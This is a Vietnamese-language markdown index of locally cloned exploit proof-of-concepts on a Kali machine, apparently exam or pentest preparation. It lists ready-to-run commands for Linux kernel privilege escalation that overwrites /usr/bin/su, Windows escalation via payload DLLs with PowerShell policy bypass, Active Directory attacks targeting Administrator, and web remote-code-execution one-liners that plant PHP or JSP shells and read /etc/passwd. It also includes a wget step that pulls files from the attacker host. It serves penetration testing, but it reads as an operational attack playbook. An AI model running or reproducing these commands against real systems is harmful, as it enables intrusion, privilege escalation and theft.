# PoC INDEX - /home/kali/OnThi_2026/PoC

Tất cả repo đã clone sẵn (offline). Khi cần chuyển sang target:
```bash
cd /home/kali/OnThi_2026/PoC/<repo>
python3 -m http.server 8000
# target: wget http://<KALI>:8000/<file>
```

> Kiểm tra README trong từng repo trước khi chạy; một số PoC cần sửa IP/PORT hoặc build bằng MSVC trên Windows.

## 0. Bộ PoC 2026 mở rộng (đã tải offline)

| Thư mục | Nội dung |
|---|---|
| `cve_exps/` | 30+ PoC 2026 có `exp.py check/exploit`: Tomcat, GitLab, TeamCity, WordPress, ColdFusion, FUXA, Marimo, MCPJam, Rails, Metabase, Langflow, FreePBX... |
| `linux-lpe-2026/` | CopyFail, DirtyFrag, Fragnesia, DirtyClone, pedit COW, ptrace |
| `CVE-2026-PoCs/2026/` | 73 thư mục CVE 2026 (nhiều scanner/PoC cộng đồng) |
| `v12-security-pocs/` | Fragnesia C source + các PoC khác |
| `copy-fail-c/` | CopyFail bản C (đã build `exploit`, `exploit-passwd`) |
| `TrustedHive/bin/` | Prebuilt `x64_TrustedHive_Boring_Console.exe` |
| `CVE-2026-81963-TrustedDpx/bin/` | Prebuilt `dpx_client.exe`, `dpx_watcher.exe`, `dpx.dll` (mingw) |

Chi tiết: `docs/17_POC_TUNING_VA_CHAY_OFFLINE.md` và `docs/18_POC_2026_MO_RONG.md`.

## 1. Linux kernel LPE

| CVE / tên | Thư mục | Lệnh nhanh |
|---|---|---|
| CVE-2026-31431 CopyFail | `copy-fail-CVE-2026-31431/` | `python3 copy_fail_exp.py` (bản repo, hardcode su) |
| CVE-2026-31431 CopyFail C | `copy-fail-c/` | `./exploit` hoặc `./exploit-passwd` (static binary) |
| CVE-2026-43284/43500 DirtyFrag | `dirtyfrag/` | `gcc -O0 -Wall -o exp exp.c -lutil && ./exp` |
| CVE-2026-46300 Fragnesia | `CVE-2026-46300/` | `python3 CVE-2026-46300.py` hoặc `gcc -O2 -w fragnesia.c -o exp && ./exp` |
| CVE-2026-43503 DirtyClone | `CVE-2026-43503/` | `gcc -O2 -o dirtyclone CVE-2026-43503.c && ./dirtyclone` (đọc README) |
| CVE-2024-1086 | `CVE-2024-1086/` | `make && ./exploit` |
| CVE-2025-32463 sudo chroot | `CVE-2025-32463-sudo-chwoot/` | `chmod +x sudo-chwoot.sh && ./sudo-chwoot.sh` |

Lưu ý:
- CopyFail/DirtyFrag/DirtyClone/Fragnesia sửa page cache `/usr/bin/su`; **không reboot**; sau khi root có thể `echo 3 > /proc/sys/vm/drop_caches`.
- Kiểm tra `uname -a`, `unshare -Urn true` trước.
- `CVE-2026-43503.c` có thể cần compile: `gcc -O2 -o CVE-2026-43503 CVE-2026-43503.c`.

## 2. Windows LPE / DLL hijack

| CVE / tên | Thư mục | Lệnh nhanh |
|---|---|---|
| CVE-2026-50656 RoguePlanet | `RoguePlanet/` | `RoguePlanet.exe` (có sẵn binary) |
| CVE-2026-50343 Dark Elevator | `CVE-2026-50343-InstallService-EoP/` | `powershell -ep bypass -File .\exploit.ps1 -PayloadDll "C:\Users\Public\isp_exploit.dll"`; hoặc `isrun.exe shell` nếu có |
| CVE-2026-81963 TrustedHive | `TrustedHive/bin/` | prebuilt `x64_TrustedHive_Boring_Console.exe <input> <output>` |
| CVE-2026-81963 TrustedDpx | `CVE-2026-81963-TrustedDpx/bin/` | prebuilt `dpx_watcher.exe` + `dpx_client.exe` + `dpx.dll` |
| CVE-2025-29824 CLFS | `CVE-2025-29824/` | `win10_poc` / `win11_poc` (build MSVC) |
| CVE-2025-62215 | `CVE-2025-62215_Windows_Kernel_PE/` | build C++ (MSVC), xem README |
| CVE-2026-68820 afd.sys | (link) | https://github.com/fevar54/CVE-2026-68820-Mitigation-PoC- (mitigation); PoC khác trên pocindex.io |
| CVE-2026-85880 ALPC | (link) | tìm `CVE-2026-85880` trên GitHub/pocindex |
| CVE-2024-30088 / CVE-2023-21768 | (link) | https://github.com/MzHmO/Exploit-Street |

## 3. AD / Windows domain

| CVE / tên | Thư mục | Lệnh nhanh |
|---|---|---|
| CVE-2025-53779 BadSuccessor | `BadSuccessor-PoC/` | `Import-Module .\src\Invoke-BadSuccessor.ps1`; `Invoke-BadSuccessor -CheckOnly`; `Invoke-BadSuccessor -TargetUser "DOMAIN\Administrator" -OU "..."` (cần Rubeus.exe) |
| CVE-2026-54121 Certighost | `CVE-2026-54121/` | `sudo python3 certighost.py -d <DOMAIN> -u <USER> -p '<PASS>' --dc-ip <DC>` |
| CVE-2026-70229 LDAP Switcheroo | `CVE-2026-70229/` | xem README; `python3 CVE-2026-70229.py -t ldap://<DC> -u <USER> -p '<PASS>' -d <DOMAIN> --rbcd --delegate-to '<TARGET>$' --listen-ip <KALI>` |
| CVE-2025-33073 NTLM Reflection | `CVE-2025-33073/` | `python3 CVE-2025-33073.py -u '<DOMAIN>\<USER>' -p '<PASS>' --attacker-ip <KALI> --dns-ip <DC> --dc-fqdn <DC>.<DOMAIN> --target <TARGET>.<DOMAIN> --target-ip <IP>` |

Ghi chú:
- BadSuccessor cần `Rubeus.exe` (tool có tại `tools/windows/Rubeus.exe`).
- `nxc ldap <DC> -u user -p pass -M badsuccessor` để check.
- `nxc smb <TARGET> -u user -p pass -M ntlm_reflection` để check.

## 4. Web CVE

| CVE / tên | Thư mục | Lệnh nhanh |
|---|---|---|
| CVE-2026-109618/109619 PHP2Shell | `php2shell-CVE-2026-109618-CVE-2026-109619-PoC/` | `python3 poc_109618.py -u http://<IP>/index.php -c 'id>px.php' --fetch /px.php` |
| CVE-2026-142748 NemesIIS | `CVE-2026-142748/` | `python3 poc.py --target http://<IP>` (marker); bản full command: `nemesiis_poc.py --cmd whoami` |
| CVE-2026-85706 GitLab | `CVE-2026-85706/` | `python3 exploit.py http://<IP> --read /etc/passwd` |
| CVE-2025-55182 React2Shell | `react2shell-poc/` | `python3 react2shell-poc.py -t http://<IP> --check`; `-c 'id'` |
| CVE-2025-24813 Tomcat | `CVE-2025-24813/` | `python3 exploit.py <target> <payload> <session> <trigger>` |
| CVE-2025-49113 Roundcube | `CVE-2025-49113/` | `python3 CVE-2025-49113.py <url> <user> <pass> <cmd>` |
| CVE-2025-32432 Craft CMS | `CVE-2025-32432/` | `python3 exploit.py -u http://<IP> -c 'id'` |
| CVE-2024-4577 PHP-CGI | `CVE-2024-4577/` | `python3 watchTowr-vs-php_cve-2024-4577.py -c "<?php system('whoami');?>" -t http://<IP>/test.php` |
| CVE-2024-23897 Jenkins | `CVE-2024-23897/` | `python3 jenkins_fileread.py --url http://<IP>:8080 --file /etc/passwd` |
| CVE-2024-27198 TeamCity | `RCity-CVE-2024-27198/` | `python3 RCity.py -t http://<IP>:8111 -c id` |
| CVE-2024-4040 CrushFTP | `CrushFTP-CVE-2024-4040-illdeed/` | `python3 CVE-2024-4040.py http://<IP>:8080 --valid_username crushadmin` |
| CVE-2024-4879 ServiceNow | `CVE-2024-4879/` | `nuclei -t servicenow.yaml -l targets.txt` hoặc `python3 exp.py -i https://<IP>` |
| CVE-2025-31324 SAP | `CVE-2025-31324_PoC/` | `python3 PoC.py --host <IP> --port 50000 --endpoint /developmentserver/metadatauploader --file shell.jsp ...` |

## 5. Web helpers

| Tool | Thư mục | Ghi chú |
|---|---|---|
| php_filter_chain_generator | `php_filter_chain_generator/` | LFI -> RCE |
| jwt_tool | `jwt_tool/` | JWT tamper/crack |
| Gopherus | `Gopherus/` | SSRF gopher -> Redis/MySQL/FastCGI |
| ysoserial | `tools/web/ysoserial-all.jar` | Java deserialization |

## 6. Chưa clone (dùng link khi có Internet)

- CVE-2025-29927 Next.js: chỉ cần header, không cần repo.
- CVE-2024-37085 ESXi: thao tác AD group `ESX Admins`.
- CVE-2026-68820: tìm trên https://pocindex.io/CVE-2026-68820
- CVE-2026-85880: tìm trên https://pocindex.io/CVE-2026-85880
- Exploit-Street (Windows LPE list): https://github.com/MzHmO/Exploit-Street

## 7. Kiểm tra nhanh trước khi dùng

```bash
# Linux PoC
file <binary>
gcc --version
uname -r

# Windows PoC
file <exe/dll>          # cần PE32+ x86-64
# trên Windows:
whoami /all
wmic os get buildnumber
```

Nếu PoC không chạy: đọc README, kiểm tra version/kiến trúc, dependency (`pip install requests`), tham số, và thử bản PoC khác trong danh sách.
